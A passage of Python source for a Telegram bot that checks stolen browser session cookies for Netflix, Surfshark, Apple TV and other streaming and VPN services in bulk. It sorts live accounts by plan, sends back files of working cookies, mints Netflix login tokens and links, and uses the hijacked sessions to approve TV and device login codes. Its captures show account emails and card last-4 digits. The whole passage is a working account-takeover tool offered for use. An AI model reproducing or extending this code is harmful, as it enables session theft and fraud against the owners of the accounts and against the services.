            "✅ <b>Apple TV linked!</b>\n\n"
            "Linked as %s (tried %d account(s)). The full capture "
            "is in the file below — it is too long for one message."
            % (uiformat.safe(label), result["tried"]))
        stamp = time.strftime("%Y%m%d_%H%M%S")
        await _edit_or_send_file(
            progress_msg, update.message, full, short,
            "apple_capture_%s.txt" % stamp,
            "🍎 Full Apple TV capture — %s" % label)
    else:
        await _safe_edit(
            progress_msg,
            apple.format_apple_failure(
                result["verdict"], result["tried"], result["total"],
                result.get("last_detail") or ""),
            parse_mode="HTML")


def _surfshark_intro(context):
    """Prompt text for the Surfshark mode (accounts loaded?)."""
    loaded = len(context.user_data.get("surfshark_valid_accounts") or [])
    if loaded:
        return (
            "🛡️ Surfshark mode — %d valid account(s) already loaded.\n\n"
            "Just send the 6-character DEVICE login code from "
            "my.surfshark.com (logged-in app → Settings → My account "
            "→ Enter login code) and I'll approve it with the first "
            "live account. Codes expire after 5 minutes — send it fast."
            % loaded)
    return (
        "🛡️ Surfshark mode — send a Surfshark cookie file first\n"
        "(.txt, Netscape export) or a .zip of cookie files. It must "
        "contain the `_sstk` / `_ssrtk` session cookies. I'll check "
        "the session and show the full capture (email, plan, status, "
        "expiry, card last-4, devices, orders).\n\n"
        "Then send the 6-character DEVICE login code from "
        "my.surfshark.com and I'll approve it — the device is then "
        "logged in. This is NOT a TV code; Surfshark is a VPN. "
        "Codes expire after 5 minutes, send it fast.")


async def cmd_surfshark(update: Update, context: ContextTypes.DEFAULT_TYPE):
    context.user_data["mode"] = MODE_SURFSHARK
    await _reply_text_retry(update.message,_surfshark_intro(context))


def _extract_surfshark_code(text):
    """6 alphanumeric chars — the Surfshark device login code."""
    cleaned = "".join((text or "").split()).upper().replace("-", "")
    if len(cleaned) == 6 and cleaned.isalnum():
        return cleaned
    return ""


async def _handle_surfshark_load(update, context, data, filename):
    """Surfshark check mode: a cookie file or an archive of cookie
    files.

    Single file: the cookie file (it must contain the _sstk /
    _ssrtk session cookies) is checked and the full capture shown,
    then the 6-character DEVICE login code is asked for. Archive:
    the members are parsed one by one, only files with a Surfshark
    session cookie are kept and checked in bulk (one progress
    message + a results file + a valid ZIP of the premium
    accounts). The "no session" error fires only when NO file has
    a session cookie. Only premium / with-plan accounts are added.
    This is a DEVICE login code, not a TV code — Surfshark is a
    VPN, there is no TV activation.
    """
    progress_msg = await _reply_text_retry(
        update.message, "🛡️ Checking your Surfshark session…")
    if _is_archive(data, filename):
        try:
            members = await asyncio.to_thread(
                _extract_archive_members, data, filename)
        except ValueError as exc:
            await _safe_edit(progress_msg, "❌ %s" % exc)
            return
        cfg = _SERVICE_ARCHIVE["surfshark"]
        kept = await asyncio.to_thread(
            _parse_members_for_cookie, members, cfg["parse"],
            cfg["cookies"])
        if not kept:
            await _safe_edit(
                progress_msg,
                uiformat.no_session_card(
                    "Surfshark", cfg["cookie_label"],
                    steps_hint=cfg["no_session_steps"]),
                parse_mode="HTML")
            return
        accounts = [{"cookies": cookies, "capture": {},
                     "name": name, "blob": blob}
                    for name, cookies, blob in kept]
        names = [name for name, _c, _b in kept]
        return await _handle_service_bulk(
            update, context, cfg, accounts, names, filename)
    try:
        cookies = await asyncio.to_thread(
            surfshark.parse_surfshark_cookies_bytes, data)
    except Exception:
        await _safe_edit(progress_msg,
                         "❌ Could not read that file — send a "
                         "Surfshark cookie export (.txt) again.")
        return
    if not surfshark.validate_cookies(cookies):
        await _safe_edit(
            progress_msg,
            uiformat.no_session_card(
                "Surfshark", "_sstk / _ssrtk",
                steps_hint=[
                    "Open my.surfshark.com in your browser while "
                    "logged in.",
                    "Export the cookies (Cookie-Editor / "
                    "EditThisCookie → Export as .txt or .json).",
                    "Send the exported file here.",
                    "Do NOT log out — logging out invalidates the "
                    "session.",
                ]),
            parse_mode="HTML")
        return
    result = await asyncio.to_thread(surfshark.check_one_account,
                                     cookies)
    verdict = result.get("verdict") or "failed"
    cap = result.get("account") or {}
    label = cap.get("email") or cap.get("user_id") or "1 account"
    plan = cap.get("plan")
    if result.get("ok"):
        # Premium (subscription active) — the only kind added.
        _store_surfshark_accounts(context, [{"cookies": cookies,
                                             "capture": cap}])
        prompt = (
            "\n\nNow send the 6-character DEVICE login code from "
            "my.surfshark.com (logged-in Surfshark app → Settings "
            "→ My account → Enter login code) and I'll approve it. "
            "Codes expire after 5 minutes — send it fast.")
        short = ("✅ Surfshark account loaded (%s%s).\n\n"
                 "The full capture is in the file below — it is too "
                 "long for one message.%s"
                 % (uiformat.safe(label),
                    (" — %s" % uiformat.safe(plan)) if plan else "",
                    prompt))
        full = surfshark.format_surfshark_success(cap) + prompt
        stamp = time.strftime("%Y%m%d_%H%M%S")
        await _edit_or_send_file(
            progress_msg, update.message, full, short,
            "surfshark_capture_%s.txt" % stamp,
            "🛡️ Full Surfshark capture — %s" % label)
        return
    if verdict == "expired":
        # Session alive, plan over — show the capture, never added.
        loaded = len(context.user_data.get("surfshark_valid_accounts")
                     or [])
        prompt = (
            "\n\n🆓 This is an EXPIRED account — not added. Only "
            "premium/with-plan accounts are added for device "
            "login.%s"
            % ((" You still have %d premium account(s) loaded — "
                "send the login code to use those." % loaded)
               if loaded else
               " Send a premium account's cookie file to continue."))
        short = (
            "🆓 Surfshark session checked (%s%s) — EXPIRED "
            "account.\n\n"
            "The full capture is in the file below — it is too "
            "long for one message.%s"
            % (uiformat.safe(label),
               (" — %s" % uiformat.safe(plan)) if plan else "",
               prompt))
        full = surfshark.format_surfshark_success(cap) + prompt
        stamp = time.strftime("%Y%m%d_%H%M%S")
        await _edit_or_send_file(
            progress_msg, update.message, full, short,
            "surfshark_capture_%s.txt" % stamp,
            "🛡️ Full Surfshark capture — %s" % label)
        return
    await _safe_edit(
        progress_msg,
        surfshark.format_surfshark_failure(
            verdict, 0, 0, result.get("detail") or ""),
        parse_mode="HTML")


async def _handle_surfshark_code(update, context, code):
    """A Surfshark device login code arrived: try the loaded
    accounts, one by one (max 3 per code — codes expire after 5
    minutes). An invalid_code verdict means the code itself is
    bad/expired, so trying another account with it is pointless
    and the loop stops; a dead session just moves to the next
    account.
    """
    accounts = context.user_data.get("surfshark_valid_accounts") or []
    if not accounts:
        await _reply_text_retry(update.message,
            "❌ No Surfshark accounts loaded — send a Surfshark "
            "cookie file first, then the 6-character login code.")
        return
    total = min(len(accounts), 3)
    progress_msg = await _reply_text_retry(
        update.message,
        surfshark.format_surfshark_progress(0, total, "starting…"))
    last_verdict = "failed"
    last_detail = ""
    for idx, acc in enumerate(accounts[:total], start=1):
        await _safe_edit(
            progress_msg,
            surfshark.format_surfshark_progress(
                idx - 1, total, "trying account %d/%d…"
                % (idx, total)))
        result = await asyncio.to_thread(
            surfshark.submit_login_code, acc.get("cookies") or {},
            code)
        last_verdict = result.get("verdict") or "failed"
        last_detail = result.get("detail") or ""
        if result.get("ok"):
            cap = acc.get("capture") or {}
            label = (cap.get("email") or cap.get("user_id")
                     or "Surfshark account")
            await _safe_edit(
                progress_msg,
                "✅ <b>Device logged in!</b>\n\n"
                "The code was accepted — the device is now logged "
                "in as %s (tried %d account(s))."
                % (uiformat.safe(label), idx),
                parse_mode="HTML")
            return
        if last_verdict == "invalid_code":
            break
    await _safe_edit(
        progress_msg,
        surfshark.format_surfshark_failure(last_verdict, total, total,
                                           last_detail),
        parse_mode="HTML")


async def on_text(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Plain text: a TV code does something; anything else is ignored.

    Auto-detected like the reference bot — the user just pastes the
    code from the TV. An 8-digit code is Netflix, a 6-digit code is
    Max; in the matching mode the code is tried right away.
    """
    text = update.message.text or ""
    mode = context.user_data.get("mode")
    if mode == MODE_APPLE:
        code = apple.extract_apple_code(text)
        if code:
            await _handle_apple_code(update, context, code)
            return
        await _reply_text_retry(update.message,
            "Send the TV activation code from your TV (4–8 "
            "characters, from link.apple.com) — the file must "
            "already be loaded. Send /appletv, then the cookie "
            "file, then the code.")
        return
    if mode == MODE_SURFSHARK:
        # Device login code (NOT a TV code): 6 alphanumeric chars
        # from my.surfshark.com, approved by a loaded session.
        code = _extract_surfshark_code(text)
        if not code:
            await _reply_text_retry(update.message,
                "Send the 6-character DEVICE login code from "
                "my.surfshark.com (logged-in app → Settings → My "
                "account → Enter login code) — the file must "
                "already be loaded. Send /surfshark, then the "
                "cookie file, then the code.")
            return
        await _handle_surfshark_code(update, context, code)
        return
    if mode == MODE_PLEX:
        code = plex.extract_plex_code(text)
        if not code:
            await _reply_text_retry(update.message,
                "Send the 4-character code from your TV (like 6N84).")
            return
        await _handle_plex_code(update, context, code)
        return
    if mode == MODE_PRIMEVIDEO:
        # Prime Video TV login goes through Amazon CBL, executed on
        # the VPS (amazon.com is shadowbanned from the sandbox).
        code = primevideo.extract_primevideo_code(text)
        if not code:
            await _reply_text_retry(update.message,
                "Send the 6-character code from your TV (like CZ3SQV).")
            return
        await _handle_primevideo_code(update, context, code)
        return
    if mode == MODE_SPOTIFY:
        # No requests endpoint submits a Spotify pair code — the
        # pair flow needs a logged-in browser at spotify.com/pair.
        # Answer honestly instead of pretending the code worked.
        status = spotify.pair_activation_status()
        await _reply_text_retry(update.message,
            "🎵 *Spotify TV pairing is not possible from the bot.*\n\n"
            "%s\n\n"
            "To pair a TV, open spotify.com/pair in a browser while\n"
            "logged in and enter the code there. Send a Spotify\n"
            "cookie file here instead and I'll check the session\n"
            "and show the full capture."
            % status.get("detail", ""))
        return
    if mode == MODE_CRUNCHY:
        code = crunchy.extract_crunchy_code(text)
        if not code:
            await _reply_text_retry(update.message,
                "Send the 6-character code from your TV (like QQ9YV2).")
            return
        await _handle_crunchy_code(update, context, code)
        return
    if mode == MODE_MAXTV:
        code = maxtv.extract_max_code(text)
        if not code:
            await _reply_text_retry(update.message,
                "Send the 6-digit code from your TV (like 477-552).")
            return
        await _handle_maxtv_code(update, context, code)
        return
    code = tvlogin.extract_tv_code(text)
    if not code:
        if mode == MODE_TVLOGIN:
            await _reply_text_retry(update.message,
                "Send the 8-digit code from your TV (like 6365-4231).")
        return
    await _handle_tvlogin_code(update, context, code)


async def _mint_all(sessions, progress_cb=None):
    """Mint tokens for all sessions: VPS first, local fallback.

    Returns (result_dict, via) where result_dict is the
    checker.mint_tokens shape and via is "vps" or
    "local (VPS unreachable)".
    """
    result = await vpscheck.run_on_vps(sessions, mode="mint",
                                       progress_cb=progress_cb)
    if result is not None:
        return result, "vps"
    result = await checker.mint_tokens(sessions,
                                       progress_cb=progress_cb)
    return result, "local (VPS unreachable)"


async def _handle_nftoken(update: Update, context, data, filename):
    """NF Token mode: mint a fresh login token for EVERY session in
    the file (not just the first one) and send a results file.

    One session: the links are replied directly. Many sessions: one
    progress message (checked/minted/failed) + a results file with
    the token + PC / Phone / TV / Login links per working session
    and the verdict per failed one. Tokens live ~1 hour.

    (The old code used links["pc"] — the link key is "desktop",
    so a successful mint crashed with KeyError and the user got
    no links at all. Fixed here.)
    """
    sessions = await asyncio.to_thread(cookiefile.parse_bytes, data,
                                       filename)
    if not sessions:
        await _reply_text_retry(update.message,
            uiformat.no_session_card(
                "Netflix", "NetflixId",
                steps_hint=[
                    "Send a Netscape .txt export, raw "
                    "`NetflixId=` lines, a .json export, or an "
                    "archive of those.",
                    "The file must contain a NetflixId (or "
                    "SecureNetflixId) session cookie from a "
                    "logged-in browser.",
                    "Do NOT log out — logging out kills the session.",
                ]),
            parse_mode="HTML")
        return
    if len(sessions) == 1:
        result, _via = await _mint_all(sessions)
        results = result.get("results") or []
        res = results[0] if results else {"ok": False,
                                          "error": "mint failed"}
        if not res.get("ok"):
            await _reply_text_retry(update.message,
                "❌ Could not mint a token: %s"
                % (res.get("error") or "?"))
            return
        links = res.get("links") or {}
        expires = res.get("expires_text") or "today"
        await _reply_text_retry(update.message,
            "🔑 *Login links* (fresh token, expires %s)\\n\\n"
            "🖥️ PC: %s\\n\\n"
            "📱 Phone: %s\\n\\n"
            "📺 TV: %s\\n\\n"
            "The token is short-lived — use the links today, and "
            "don't share them (anyone with a link signs into the "
            "account)."
            % (expires, links.get("desktop", "?"),
               links.get("phone", "?"), links.get("tv", "?")),
            parse_mode="Markdown")
        return
    progress_msg = await _reply_text_retry(
        update.message,
        checker.format_mint_progress(0, len(sessions), 0, 0),
        parse_mode="HTML")
    last_edit = [0.0]
    last_text = [""]

    def _on_mint_progress(done, tot, minted_n, failed):
        now = time.time()
        if done < tot and now - last_edit[0] < EDIT_MIN_INTERVAL_S:
            return
        text = checker.format_mint_progress(done, tot, minted_n,
                                            failed)
        if text == last_text[0]:
            return
        last_text[0] = text
        last_edit[0] = now
        asyncio.get_event_loop().create_task(
            _safe_edit(progress_msg, text, parse_mode="HTML"))

    result, via = await _mint_all(sessions,
                                  progress_cb=_on_mint_progress)
    if result.get("aborted") and result.get("reason") == \
            "network_unreachable":
        await _safe_edit(
            progress_msg,
            checker.format_network_abort(
                result["total"], result["failed"],
                result["elapsed_s"]),
            parse_mode="HTML")
        return
    results = result.get("results") or []
    minted_n = result.get("minted", 0)
    summary = ("<b>%s Tokens minted</b>\n"
               "──────────────────\n"
               "<pre>%s</pre>\n"
               "Tokens are short-lived (~1 hour) — use the links "
               "today, and don't share them."
               % (uiformat.pe("key", "🔑"), uiformat.table_block([
                   ("Checked", "%d/%d" % (len(sessions),
                                          len(sessions))),
                   ("Minted", str(minted_n)),
                   ("Failed", str(result.get("failed", 0))),
                   ("Took", "%.0fs" % result.get("elapsed_s", 0)),
               ])))
    if via != "vps":
        summary += "\n\nℹ️ Checked locally — the VPS was unreachable."
    await _safe_edit(progress_msg, summary, parse_mode="HTML")
    stamp = time.strftime("%Y%m%d_%H%M%S")
    await _reply_document_retry(update.message,
        document=io.BytesIO(
            checker.render_mint_results(results, filename).encode(
                "utf-8")),
        filename="nftokens_%dminted_%s.txt" % (minted_n, stamp),
        caption="🔑 %d tokens from %d sessions — use them today "
                "(~1h)" % (minted_n, len(sessions)))


async def _handle_check(update: Update, context, sessions, filename,
                      filter_free=False):
    # Button taps arrive as callback queries: update.message is None
    # there — reply to the message the button belongs to instead.
    msg = update.message
    if msg is None and update.callback_query is not None:
        msg = update.callback_query.message
    total = len(sessions)
    if _bulk_already_running(update, "netflix"):
        await _reply_text_retry(
            msg,
            "⏳ A Netflix check is already running — wait for it to "
            "finish, then send the file again.")
        return None
    stop_flag = [False]
    context.user_data["stop_flag"] = stop_flag
    stop_kb = InlineKeyboardMarkup([
        [uiformat.ibtn("Stop", "stop", slot="cross")]])
    try:
        progress_msg = await _reply_text_retry(
            msg, checker.format_progress(0, total, 0, 0, 0),
            reply_markup=stop_kb, parse_mode="HTML")
    except Exception:
        # Even the retried send failed (egress fully down) — say so
        # instead of dying silently; the user can resend the file.
        # The notice itself must not raise: if Telegram is still
        # unreachable, swallow it.
        context.user_data.pop("stop_flag", None)
        await _telegram_call(
            lambda: msg.reply_text(
                "❌ Could not reach Telegram to start the Netflix check "
                "(network timeout). Send the file again in a bit."),
            attempts=2, swallow=True)
        return None
    task = _spawn_bulk_task(_run_netflix_check(
        update, context, msg, sessions, filename, filter_free,
        stop_flag, stop_kb, progress_msg))

    def _release(_t, _u=update):
        _bulk_release(_u, "netflix")

    task.add_done_callback(_release)
    _bulk_claim(update, "netflix", task)
    return task


async def _run_netflix_check(update, context, msg, sessions, filename,
                             filter_free, stop_flag, stop_kb,
                             progress_msg):
    """The actual Netflix batch — runs in a background task spawned
    by _handle_check, so the update is never held hostage by a slow
    check and the progress message keeps updating (heartbeat) while
    it runs. A crash inside the task edits the progress message
    instead of dying silently.
    """
    total = len(sessions)
    started_at = time.time()
    last_edit = [0.0]  # last SUCCESSFUL progress-edit time
    last_text = [""]
    # "via": where the batch is running ("starting" -> "vps" ->
    # "local" on fallback). "last_update": time of the last
    # progress callback from the runner, so the message can say
    # honestly how fresh the counts are instead of showing a
    # frozen 1/192 while the VPS works underneath.
    state = {"done": 0, "hits": 0, "failed": 0, "filtered": 0,
             "via": "starting", "last_update": None}

    def _progress_text():
        text = checker.format_progress(
            state["done"], total, state["hits"], state["failed"],
            state["filtered"])
        elapsed = int(time.time() - started_at)
        if state["via"] == "vps":
            status = "☁️ Checking on VPS… • ⏱ %ds elapsed" % elapsed
            last = state["last_update"]
            if last is None:
                status += " • waiting for the first VPS update…"
            else:
                ago = int(time.time() - last)
                status += " • VPS update %ds ago" % ago
            text += "\n" + status
        elif state["via"] == "local":
            text += ("\n💻 Checking locally (VPS unreachable) • "
                     "⏱ %ds elapsed" % elapsed)
        elif elapsed > 0:
            text += "\n⏱ %ds elapsed — starting…" % elapsed
        return text

    def _on_progress(done, tot, hits, failed, filtered=0):
        state.update({"done": done, "hits": hits, "failed": failed,
                      "filtered": filtered,
                      "last_update": time.time()})
        now = time.time()
        if done < tot and now - last_edit[0] < EDIT_MIN_INTERVAL_S:
            return
        text = _progress_text()
        if text == last_text[0]:
            return
        last_text[0] = text
        last_edit[0] = now
        asyncio.get_event_loop().create_task(
            _safe_edit(progress_msg, text, reply_markup=stop_kb,
                       parse_mode="HTML"))

    async def _heartbeat():
        # Re-edit every NETFLIX_HEARTBEAT_INTERVAL_S even when no
        # session has finished, so the elapsed timer ticks and the
        # VPS state stays visible while the batch runs underneath.
        # last_edit/last_text move ONLY when the edit actually
        # lands — a failed edit (egress flap) must not count as
        # "the message moved", or the bar would sit frozen while
        # the heartbeat thinks it ticked.
        while True:
            await asyncio.sleep(NETFLIX_HEARTBEAT_INTERVAL_S)
            now = time.time()
            if now - last_edit[0] < 4.0:
                continue
            text = _progress_text()
            if text == last_text[0]:
                continue
            if await _safe_edit(progress_msg, text,
                                reply_markup=stop_kb,
                                parse_mode="HTML"):
                last_text[0] = text
                last_edit[0] = now

    try:
        heartbeat_task = asyncio.create_task(_heartbeat())
        try:
            # VPS first (the permanent ReadTimeout fix — the sandbox
            # egress flaps, the VPS does not); local fallback when
            # the VPS is unreachable, with a clear note. Never a hang.
            # Say so on the progress message right away: the user
            # must see "Checking on VPS…" instead of a bare 0/192
            # while the batch runs underneath.
            state["via"] = "vps"
            asyncio.get_event_loop().create_task(
                _safe_edit(progress_msg, _progress_text(),
                           reply_markup=stop_kb, parse_mode="HTML"))
            result = await vpscheck.run_on_vps(
                sessions, mode="check", progress_cb=_on_progress,
                stop_flag=stop_flag, filter_free=filter_free)
            via = "vps"
            if result is None:
                via = "local (VPS unreachable)"
                state["via"] = "local"
                result = await checker.run_batch(
                    sessions, concurrency=checker.DEFAULT_CONCURRENCY,
                    progress_cb=_on_progress, filter_free=filter_free,
                    stop_flag=stop_flag)
        finally:
            heartbeat_task.cancel()
            try:
                await heartbeat_task
            except asyncio.CancelledError:
                pass
    except Exception as exc:  # noqa: BLE001 - report, don't die silent
        context.user_data.pop("stop_flag", None)
        await _safe_edit(
            progress_msg,
            "❌ Netflix check stopped unexpectedly (%s) — send the "
            "file again." % type(exc).__name__,
            reply_markup=None, parse_mode="HTML")
        return
    context.user_data.pop("stop_flag", None)
    hits = result["hits"]
    # Keep the hits so a TV code sent later has accounts to try.
    _store_valid_accounts(context, hits)
    if result.get("aborted") and result.get("reason") == \
            "network_unreachable":
        # The sessions were NOT proven dead — say so clearly
        # instead of "all sessions are dead".
        await _safe_edit(
            progress_msg,
            checker.format_network_abort(
                result["total"], result["failed"],
                result["elapsed_s"]),
            reply_markup=None, parse_mode="HTML")
        return
    notes = []
    if via != "vps":
        notes.append("Checked locally — the VPS was unreachable")
        proxy_note = proxyconf.describe_proxy()
        if proxy_note != "proxy: direct":
            notes.append(proxy_note)
    if result.get("reason") == "batch_timeout":
        notes.append("Batch stopped at the time limit — partial "
                     "results")
    summary = checker.format_batch_summary(
        result["total"], len(hits), result["failed"],
        result["elapsed_s"], filtered=result.get("filtered", 0),
        stopped=result.get("stopped", False),
        note=" • ".join(notes) or None)
    # Final edit drops the Stop button.
    await _safe_edit(progress_msg, summary, reply_markup=None,
                     parse_mode="HTML")
    if not hits:
        await _reply_text_retry(
            msg,
            "No live accounts in this batch — all %d sessions are dead."
            % result["total"])
        return
    results_text = checker.render_results_file(hits, filename)
    cookies_text = checker.render_cookies_file(hits)
    stamp = time.strftime("%Y%m%d_%H%M%S")
    await _reply_document_retry(
        msg,
        io.BytesIO(results_text.encode("utf-8")),
        filename="results_%dhits_%s.txt" % (len(hits), stamp),
        caption="✅ %d hits from %d cookies" % (len(hits), result["total"]))
    await _reply_document_retry(
        msg,
        io.BytesIO(cookies_text.encode("utf-8")),
        filename="cookies_%dhits_%s.txt" % (len(hits), stamp),
        caption="🍪 All %d cookies (NetflixId= format)" % len(hits))
    # Split files by category: Former / Free / With Plan — one
    # results file + one cookies file per non-empty group.
    for cat, group in checker.split_hits(hits).items():
        label = checker.CATEGORY_LABELS.get(cat, cat)
        g_results = checker.render_results_file(group, filename)
        g_cookies = checker.render_cookies_file(group)
        await _reply_document_retry(
            msg,
            io.BytesIO(g_results.encode("utf-8")),
            filename="results_%s_%dhits_%s.txt"
                     % (cat, len(group), stamp),
            caption="📂 %s: %d hits" % (label, len(group)))
        if g_cookies:
            await _reply_document_retry(
                msg,
                io.BytesIO(g_cookies.encode("utf-8")),
                filename="cookies_%s_%dhits_%s.txt"
                         % (cat, len(group), stamp),
                caption="🍪 %s cookies: %d" % (label, len(group)))


# Sentinel returned by _telegram_call when a swallowed send never
# landed. (A plain None cannot be used: real Telegram sends return
# a Message, but a send whose result is None still LANDED.)
_SEND_FAILED = object()


async def _telegram_call(send, attempts=4, delays=None, swallow=False):
    """Run ONE Telegram send with backoff retries.

    ``send`` is a zero-arg callable returning the awaitable that
    performs the send (e.g. ``lambda: msg.reply_text(...)``). The
    sandbox egress flaps, so a single Telegram API call can raise
    telegram.error.TimedOut even though the bot is alive -- without
    a retry that one timeout kills the whole handler and leaves a
    button dead (proven live: cmd_help died on reply_text, and
    _handle_service_bulk died on its FIRST progress send so the
    54-account Apple check never ran). Every handler send in this
    file goes through this helper (directly or via the wrappers
    below) so one TimedOut never kills a handler or a button tap.
    Backoff comes from ``delays`` (module constants, looked up at
    call time so tests can patch them to zeros). After the last
    attempt the failure is re-raised unless ``swallow`` is True.
    A retry can duplicate the message when the first attempt
    actually landed but its response was lost -- harmless for
    progress/status messages.
    """
    if delays is None:
        delays = _SEND_RETRY_DELAYS
    last_exc = None
    for attempt in range(attempts):
        try:
            return await send()
        except Exception as exc:  # noqa: BLE001 - retry, then raise
            last_exc = exc
            if attempt + 1 < attempts:
                await asyncio.sleep(
                    delays[min(attempt, len(delays) - 1)])
    if swallow:
        return _SEND_FAILED
    raise last_exc



async def _reply_text_retry(msg, text, attempts=4, parse_mode=None,
                            reply_markup=None):
    """Send a message, retrying transient Telegram/egress timeouts.

    The last failure is re-raised so the caller can report it
    instead of silently dropping the flow.
    """
    return await _telegram_call(
        lambda: msg.reply_text(
            text, parse_mode=parse_mode, reply_markup=reply_markup),
        attempts=attempts)


async def _reply_document_retry(msg, document, filename, caption=None,
                                attempts=3):
    """Send a document, retrying transient Telegram/egress timeouts
    (same flap as _reply_text_retry). Re-raises the last failure.
    The BytesIO position is reset before each attempt.
    """
    async def _send():
        if hasattr(document, "seek"):
            document.seek(0)
        return await msg.reply_document(
            document=document, filename=filename, caption=caption)

    return await _telegram_call(_send, attempts=attempts)


async def _safe_edit(message, text, reply_markup=None, parse_mode=None):
    """Edit a message, swallowing "not modified" / transient errors.

    ``parse_mode`` is passed through for the rich (HTML) messages
    built by uiformat; plain-text messages leave it unset. Each
    attempt is retried twice (0.5s / 1s) so one egress flap does
    not lose the edit; after the last failure the edit is dropped
    silently -- the next progress edit corrects the message.
    Returns True when the edit landed, False when it never did
    (callers that track "last successful edit" need the answer).
    """
    ok = await _telegram_call(
        lambda: message.edit_text(text, reply_markup=reply_markup,
                                  parse_mode=parse_mode),
        attempts=3, delays=_EDIT_RETRY_DELAYS, swallow=True)
    return ok is not _SEND_FAILED


async def _safe_answer(query, text=None, show_alert=False):
    """Answer a callback query, retrying transient timeouts.

    A failed answer must never kill the button handler -- the tap
    is already acknowledged server-side (answerCallbackQuery 200)
    and the follow-up reply is what the user actually sees. So
    failures are swallowed after the retries.
    """
    await _telegram_call(
        lambda: query.answer(text=text, show_alert=show_alert),
        attempts=3, swallow=True)


async def _safe_query_edit(query, text, reply_markup=None,
                           parse_mode=None):
    """Edit the message behind a callback query, with retries.

    If the edit still fails after the retries (egress down hard),
    the same text is sent as a new message so the user still sees
    it -- an edit that never lands must not swallow the reply.
    That fallback send is itself retried; if it also fails, the
    update is dropped silently rather than killing the handler.
    """
    edited = await _telegram_call(
        lambda: query.edit_message_text(
            text, reply_markup=reply_markup, parse_mode=parse_mode),
        attempts=3, swallow=True)
    if edited is _SEND_FAILED:
        # Edit never landed: fall back to a fresh message.
        await _telegram_call(
            lambda: query.message.reply_text(
                text, parse_mode=parse_mode, reply_markup=reply_markup),
            attempts=3, swallow=True)


async def on_document(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        data, filename = await _download_document(update)
    except ValueError as exc:
        await _reply_text_retry(update.message,"❌ %s" % exc)
        return
    except Exception:
        await _reply_text_retry(update.message,
            "❌ Could not download that file — try sending it again.")
        return
    context.user_data.setdefault("mode", MODE_CHECK)
    if context.user_data.get("mode") == MODE_NFTOKEN:
        context.user_data["mode"] = MODE_CHECK
        await _handle_nftoken(update, context, data, filename)
        return
    if context.user_data.get("mode") == MODE_MAXTV:
        await _handle_maxtv_load(update, context, data, filename)
        return
    if context.user_data.get("mode") == MODE_CRUNCHY:
        await _handle_crunchy_load(update, context, data, filename)
        return
    if context.user_data.get("mode") == MODE_SPOTIFY:
        await _handle_spotify_load(update, context, data, filename)
        return
    if context.user_data.get("mode") == MODE_PRIMEVIDEO:
        await _handle_primevideo_load(update, context, data, filename)
        return
    if context.user_data.get("mode") == MODE_PLEX:
        await _handle_plex_load(update, context, data, filename)
        return
    if context.user_data.get("mode") == MODE_APPLE:
        await _handle_apple_load(update, context, data, filename)
        return
    if context.user_data.get("mode") == MODE_SURFSHARK:
        await _handle_surfshark_load(update, context, data, filename)
        return
    # Check mode: parse first, then ask about the free-cookie filter
    # (same as the reference bot) before starting the batch.
    try:
        sessions = await asyncio.to_thread(cookiefile.parse_bytes, data,
                                           filename)
    except ValueError as exc:
        await _reply_text_retry(update.message,"❌ %s" % exc)
        return
    if not sessions:
        await _reply_text_retry(update.message,
            uiformat.no_session_card(
                "Netflix", "NetflixId",
                steps_hint=[
                    "Send a Netscape .txt export, raw "
                    "`NetflixId=` lines, a .json export, or an "
                    "archive of those.",
                    "The file must contain a NetflixId (or "
                    "SecureNetflixId) session cookie from a "
                    "logged-in browser.",
                    "Do NOT log out — logging out kills the session.",
                ]),
            parse_mode="HTML")
        return
    if context.user_data.get("mode") == MODE_TVLOGIN:
        await _handle_tvlogin_load(update, context, sessions, filename)
        return
    context.user_data["pending_check"] = {
        "sessions": sessions, "filename": filename}
    filter_kb = InlineKeyboardMarkup([
        [uiformat.ibtn("Yes", "filter:yes", slot="confirm"),
         uiformat.ibtn("No", "filter:no", slot="cancel")]])
    await _reply_text_retry(update.message,
        "📦 Found %d cookies.\n\n"
        "🆓 Do you want to filter free cookies?\n"
        "(Skip hits where Plan is Unknown)"
        % len(sessions), reply_markup=filter_kb)


# ---------------------------------------------------------------- selftest
async def _selftest(path, outdir, concurrency):
    sessions = cookiefile.parse_file(path)
    print("parsed %d session(s) from %s" % (len(sessions), path))
    if not sessions:
        return 1
    total = len(sessions)
    print(checker.format_progress(0, total, 0, 0, 0))
    result = await checker.run_batch(
        sessions, concurrency=concurrency,
        progress_cb=lambda d, t, h, f, fl=0: print(
            checker.format_progress(d, t, h, f, fl)))
    hits = result["hits"]
    print(checker.format_batch_summary(result["total"], len(hits),
                                       result["failed"],
                                       result["elapsed_s"],
                                       filtered=result.get("filtered", 0),
                                       stopped=result.get("stopped", False)))
    os.makedirs(outdir, exist_ok=True)
    stamp = time.strftime("%Y%m%d_%H%M%S")
    rp = os.path.join(outdir, "results_%dhits_%s.txt" % (len(hits), stamp))
    cp = os.path.join(outdir, "cookies_%dhits_%s.txt" % (len(hits), stamp))
    with open(rp, "w", encoding="utf-8") as fh:
        fh.write(checker.render_results_file(hits, os.path.basename(path)))
    with open(cp, "w", encoding="utf-8") as fh:
        fh.write(checker.render_cookies_file(hits))
    print("wrote %s" % rp)
    print("wrote %s" % cp)
    return 0


async def _on_error(update, context):
    """Global error handler: log handler exceptions, never crash.

    With every send retried, reaching here means the egress was
    down hard for the whole backoff (~7s) or a real bug. Log it
    and move on -- one bad update must never take the bot down.
    """
    log.exception("handler error: %s", context.error)


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--selftest", metavar="FILE",
                        help="check a local cookie file without Telegram")
    parser.add_argument("--out", default="selftest_out",
                        help="output dir for --selftest files")
    parser.add_argument("--concurrency", type=int, default=20)
    args = parser.parse_args()

    if args.selftest:
        raise SystemExit(asyncio.run(
            _selftest(args.selftest, args.out, args.concurrency)))

    token = _get_bot_token()
    if not token:
        print("No BOT_TOKEN set. Put it in a .env file next to bot.py:\n"
              "  BOT_TOKEN=123456:ABC...\n"
              "or export BOT_TOKEN. Use --selftest <file> to try the\n"
              "checker without Telegram.", file=sys.stderr)
        raise SystemExit(2)

    app = Application.builder().token(token).build()
    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(CommandHandler("help", cmd_help))
    app.add_handler(CommandHandler("src", cmd_src))
    app.add_handler(CommandHandler("nftoken", cmd_nftoken))
    app.add_handler(CommandHandler("tvlogin", cmd_tvlogin))
    app.add_handler(CommandHandler("maxtv", cmd_maxtv))
    app.add_handler(CommandHandler("crunchytv", cmd_crunchytv))
    app.add_handler(CommandHandler("spotify", cmd_spotify))
